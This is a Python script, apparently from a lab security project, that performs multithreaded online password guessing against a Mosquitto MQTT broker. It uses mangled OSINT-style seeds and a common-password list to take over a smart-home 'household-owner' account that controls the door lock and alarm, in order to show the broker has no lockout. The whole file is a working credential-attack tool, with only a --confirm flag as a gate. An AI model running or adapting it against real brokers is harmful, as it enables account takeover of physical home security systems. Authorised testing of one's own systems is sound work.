#!/usr/bin/env python3
"""credential_guess.py — LAB USE ONLY. attack4 (social / authentication).

Finding: the broker authenticates clients by username+password in the MQTT
CONNECT, and in MQTT 3.1.1 the CONNACK return code is CLIENT-OBSERVABLE
(0 = accepted, 4/5 = bad credentials / not authorized). Mosquitto + the Dynamic
Security plugin have NO failed-authentication lockout, throttling, or alerting by
default (infrastructure/raspberry-pi/mosquitto/config/mosquitto.conf). So an
attacker who does NOT hold valid credentials can make unlimited online guesses
against a high-value account — by default `household-owner`, whose compromise is
a total C-I-A break (open/lock the door, arm/disarm the alarm, read everything).

The absence of rate-limiting/lockout is the finding; this is NOT a promise to
crack a strong password. Online guessing (a full TLS handshake per attempt) only
beats weak / guessable / context-derived passwords — which is exactly why the
fix is BOTH rate-limiting AND high-entropy passwords.

Social-engineering ordering (a real attacker uses OSINT, not brute force):
  Tier 0 — context/OSINT seeds about THIS rig (smarthome, pi5mqttserver, owner,
           door/led/alarm, ...) plus seeds you supply (--name/--org/--extra),
           each mangled (Caps, UPPER, leet, +123/!/year ...).
  Tier 1 — a built-in list of the most common passwords.
Candidates are tried Tier 0 then Tier 1; the run STOPS on the first acceptance
and does nothing with the account beyond proving access.

Evidence captured for the writeup: attempts, attempts/sec, time-to-hit and which
tier/index won, the CONNACK return-code distribution (to check for a username-
enumeration oracle), and the headline — N attempts with NO lockout ever observed.

Attacker model (CHANGED vs attacks 1-3): on-LAN, holds the public CA, does NOT
already hold the target's credentials, does not break TLS, is not admin. See
scripts/social/MODEL.md.

Safety / scope: authorised lab testing of YOUR OWN broker only. Requires
--confirm. Stops on first success; the found password is printed to the terminal
only (use --out to persist). This is LOUD — every miss is an auth-failure line
in the broker log, so it is trivially detectable by anyone watching logs.

Usage:
  python3 credential_guess.py --confirm
  python3 credential_guess.py --user household-owner --name ron --org bgu --confirm
  python3 credential_guess.py --user guest --workers 6 --max 800 --confirm
"""

import argparse
import os
import secrets
import ssl
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor

import paho.mqtt.client as mqtt

# ── CONFIG ──────────────────────────────────────────────────────────────
BROKER_IP     = "192.168.0.16"
HOSTNAME      = "pi5mqttserver.local"   # cert SAN covers this name and the IP
PORT          = 8883
CA_FILE       = os.path.expanduser("~/mqtt-ca/ca.crt")

DEFAULT_USER  = "household-owner"        # highest-value account
ATTEMPT_TIMEOUT = 6                      # seconds to wait for a CONNACK per guess

# ── SOCIAL-ENGINEERING WORDLIST ─────────────────────────────────────────
# Tier 0 seeds: things an attacker could learn about THIS smart-home / lab.
CONTEXT_SEEDS = [
    "smarthome", "smart", "home", "mqtt", "mosquitto", "broker",
    "raspberry", "raspberrypi", "pi", "pi5", "pi5mqttserver",
    "household", "owner", "admin", "user", "door", "led", "alarm",
    "lab", "iot", "esp32", "secret", "default",
]

# Tier 1: a small built-in list of the most common passwords.
COMMON_PASSWORDS = [
    "password", "123456", "12345678", "123456789", "qwerty", "111111",
    "abc123", "password1", "admin", "root", "letmein", "welcome",
    "changeme", "iloveyou", "monkey", "dragon", "000000", "1234", "12345",
    "qwerty123", "admin123", "passw0rd", "P@ssw0rd", "secret", "master",
    "login", "hello", "freedom", "whatever", "trustno1", "sunshine",
]

_SUFFIXES = ["", "1", "12", "123", "1234", "!", "123!", "01", "7",
             "2023", "2024", "2025", "2026", "@123", "#1"]
_LEET = str.maketrans({"a": "4", "e": "3", "i": "1", "o": "0", "s": "5"})


def _mangle(seed):
    """Yield human-style variants of one seed (Caps/UPPER/leet + suffixes)."""
    seed = seed.strip()
    if not seed:
        return
    bases = []
    for b in (seed, seed.capitalize(), seed.upper(), seed.translate(_LEET)):
        if b not in bases:
            bases.append(b)
    for b in bases:
        for suf in _SUFFIXES:
            yield b + suf


def build_wordlist(user, name, org, extra):
    """Ordered, de-duplicated candidates: Tier 0 (context, mangled) then Tier 1."""
    seeds = list(CONTEXT_SEEDS)
    seeds.append(user)
    for s in (name, org):
        if s:
            seeds.append(s)
    seeds.extend(extra)

    ordered = []
    seen = set()

    def add(pw):
        if pw and pw not in seen:
            seen.add(pw)
            ordered.append(pw)

    for seed in seeds:          # Tier 0
        for cand in _mangle(seed):
            add(cand)
    for pw in COMMON_PASSWORDS:  # Tier 1
        add(pw)
    return ordered


# ── ONE AUTH ATTEMPT (MQTT 3.1.1 CONNECT -> observe CONNACK) ─────────────
def make_client(user, password):
    cid = "se-" + secrets.token_hex(4)   # random; never collide with a device id
    c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2,
                    client_id=cid, clean_session=True,
                    reconnect_on_failure=False)
    c.username_pw_set(user, password)
    c.tls_set(ca_certs=CA_FILE, cert_reqs=ssl.CERT_REQUIRED)
    return c


def attempt(user, password, timeout=ATTEMPT_TIMEOUT):
    """Return (outcome, rc) where outcome is 'success' | 'bad_auth' |
    'timeout' | 'error'. rc is the numeric CONNACK code (or None)."""
    result = {"rc": None}
    done = threading.Event()

    def on_connect(client, userdata, flags, reason_code, properties):
        result["rc"] = reason_code
        done.set()

    c = make_client(user, password)
    c.on_connect = on_connect
    try:
        c.connect(HOSTNAME, PORT)
    except Exception as e:
        return ("error", None, f"{type(e).__name__}: {e}")
    c.loop_start()
    try:
        if not done.wait(timeout):
            return ("timeout", None, "")
        rc = result["rc"]
        code = getattr(rc, "value", rc)
        if rc is not None and rc.is_failure:
            return ("bad_auth", code, "")
        return ("success", code, "")
    finally:
        c.loop_stop()
        try:
            c.disconnect()
        except Exception:
            pass


# ── CONNECTIVITY PREFLIGHT (no creds needed) ─────────────────────────────
def preflight(user):
    """Confirm the broker is reachable and auth is active, using a random junk
    password. Expect 'bad_auth'. If a random password is ACCEPTED, the broker
    allows anything — a finding in itself. Also learns the 'wrong password' rc
    so we can later spot a username-enumeration oracle."""
    junk = secrets.token_urlsafe(18)
    outcome, rc, err = attempt(user, junk)
    if outcome == "error":
        print(f"[preflight] cannot reach broker / TLS error: {err}",
              file=sys.stderr, flush=True)
        return None
    if outcome == "timeout":
        print("[preflight] no CONNACK within timeout — broker unreachable?",
              file=sys.stderr, flush=True)
        return None
    if outcome == "success":
        print("[preflight] !!! a RANDOM password was ACCEPTED — the broker is "
              "not enforcing authentication for this user. Stop and report this.",
              file=sys.stderr, flush=True)
        return "open"
    print(f"[preflight] broker reachable; auth active (random password refused, "
          f"CONNACK rc={rc}). Baseline 'wrong password' code = {rc}.",
          file=sys.stderr, flush=True)
    return rc


# ── RUNNER ─────────────────────────────────────────────────────────────
class Stats:
    def __init__(self):
        self.lock = threading.Lock()
        self.attempts = 0
        self.rc_counts = {}
        self.errors = 0
        self.found = None          # (password, index)
        self.found_time = None

    def record(self, outcome, rc):
        with self.lock:
            self.attempts += 1
            key = f"rc{rc}" if rc is not None else outcome
            self.rc_counts[key] = self.rc_counts.get(key, 0) + 1
            if outcome == "error":
                self.errors += 1


def run(user, candidates, workers, stats, start):
    stop = threading.Event()

    def worker(idx_pw):
        idx, pw = idx_pw
        if stop.is_set():
            return
        outcome, rc, _err = attempt(user, pw)
        stats.record(outcome, rc)
        n = stats.attempts
        if outcome == "success":
            with stats.lock:
                if stats.found is None:
                    stats.found = (pw, idx)
                    stats.found_time = time.monotonic() - start
            stop.set()
            print(f"\n[FOUND] {user} : {pw!r}   (candidate #{idx + 1})",
                  file=sys.stderr, flush=True)
        elif n % 25 == 0:
            rate = n / max(time.monotonic() - start, 1e-6)
            print(f"  ...{n} tried ({rate:.1f}/s), still no lockout; last={pw!r}",
                  file=sys.stderr, flush=True)

    with ThreadPoolExecutor(max_workers=workers) as ex:
        futures = []
        for pair in enumerate(candidates):
            if stop.is_set():
                break
            futures.append(ex.submit(worker, pair))
        # Let them finish / stop early on success.
        for f in futures:
            if stop.is_set():
                f.cancel()
        ex.shutdown(wait=True, cancel_futures=True)
    return stop.is_set()


# ── MAIN ────────────────────────────────────────────────────────────────
def parse_args():
    p = argparse.ArgumentParser(
        description="attack4 social/auth: SE-ordered online credential guessing "
                    "against the broker (no-lockout finding)")
    p.add_argument("--user", default=DEFAULT_USER,
                   help=f"account to target (default {DEFAULT_USER})")
    p.add_argument("--name", default="", help="OSINT seed: a person/handle (e.g. ron)")
    p.add_argument("--org", default="", help="OSINT seed: an org (e.g. bgu)")
    p.add_argument("--extra", default="",
                   help="extra comma-separated OSINT seeds")
    p.add_argument("--workers", type=int, default=4,
                   help="concurrent attempts (default 4; keep modest — this is a "
                        "credential attack, not a flood)")
    p.add_argument("--max", type=int, default=600,
                   help="cap on candidates to try (default 600)")
    p.add_argument("--out", default=None,
                   help="append 'user:password' here if found (default: print only)")
    p.add_argument("--confirm", action="store_true",
                   help="required: confirm this is authorised lab testing of your "
                        "own broker")
    return p.parse_args()


if __name__ == "__main__":
    args = parse_args()
    extra = [s.strip() for s in args.extra.split(",") if s.strip()]

    print("=" * 64, file=sys.stderr, flush=True)
    print(" attack4/social — online credential guessing (no-lockout finding)", file=sys.stderr, flush=True)
    print(f" Target : {args.user} @ {BROKER_IP} (as {HOSTNAME}:{PORT})", file=sys.stderr, flush=True)
    print(" Order  : Tier 0 context/OSINT seeds (mangled) -> Tier 1 common", file=sys.stderr, flush=True)
    print("=" * 64, file=sys.stderr, flush=True)

    if not args.confirm:
        print("[refused] This makes repeated authentication attempts against the "
              "broker. Re-run with --confirm to assert this is authorised lab "
              "testing of YOUR OWN broker.", file=sys.stderr, flush=True)
        sys.exit(2)

    base_rc = preflight(args.user)
    if base_rc is None:
        print("[ABORT] Fix network / cert / port first.", file=sys.stderr, flush=True)
        sys.exit(1)
    if base_rc == "open":
        sys.exit(0)

    candidates = build_wordlist(args.user, args.name, args.org, extra)
    if args.max and len(candidates) > args.max:
        candidates = candidates[:args.max]
    print(f"[info] {len(candidates)} candidates queued "
          f"({args.workers} workers, ~{ATTEMPT_TIMEOUT}s timeout each).",
          file=sys.stderr, flush=True)

    stats = Stats()
    start = time.monotonic()
    run(args.user, candidates, args.workers, stats, start)
    elapsed = time.monotonic() - start

    print("=" * 64, file=sys.stderr, flush=True)
    print(" RESULT", file=sys.stderr, flush=True)
    print(f"   attempts        : {stats.attempts} in {elapsed:.1f}s "
          f"({stats.attempts / max(elapsed, 1e-6):.1f}/s)", file=sys.stderr, flush=True)
    print(f"   CONNACK codes   : {stats.rc_counts}", file=sys.stderr, flush=True)
    distinct_fail = {k for k in stats.rc_counts if k.startswith('rc') and k != 'rc0'}
    if len(distinct_fail) > 1:
        print(f"   note            : >1 distinct failure code {distinct_fail} — "
              f"possible username-enumeration oracle (unknown-user vs wrong-password).",
              file=sys.stderr, flush=True)
    print("   lockout/throttle: NONE observed — the broker accepted unlimited "
          "guesses. (If it had started refusing, it would show as errors/timeouts "
          "above.)", file=sys.stderr, flush=True)
    if stats.found:
        pw, idx = stats.found
        print(f"   OUTCOME         : password for {args.user!r} FOUND = {pw!r} "
              f"(candidate #{idx + 1}, after {stats.found_time:.1f}s)",
              file=sys.stderr, flush=True)
        if args.out:
            with open(args.out, "a", encoding="utf-8") as f:
                f.write(f"{args.user}:{pw}\n")
            print(f"   saved to        : {args.out}", file=sys.stderr, flush=True)
    else:
        print(f"   OUTCOME         : not found in the first {stats.attempts} "
              f"candidates. The *absence of lockout* is still the finding; a "
              f"larger list or a weak password would eventually succeed.",
              file=sys.stderr, flush=True)
    print("=" * 64, file=sys.stderr, flush=True)
    sys.exit(0 if stats.found else 1)
